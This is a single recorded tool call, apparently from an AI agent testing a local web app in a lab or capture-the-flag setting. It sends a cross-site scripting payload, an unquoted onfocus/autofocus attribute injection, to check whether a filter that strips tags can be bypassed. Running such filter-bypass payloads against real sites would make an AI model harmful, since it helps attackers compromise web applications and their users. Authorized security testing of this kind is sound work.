# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证无尖括号属性注入是否绕过标签剥离过滤器触发XSS","directly_call_identifier":"probe_unquoted_attr_injection_xss","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"XSS","method":"GET","query-params":"name=x onfocus=alert('XSS') autofocus=","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32787/page"},"next_movements":[{"id":"verify_img_breakout_execution","op":"doing"}]}
```

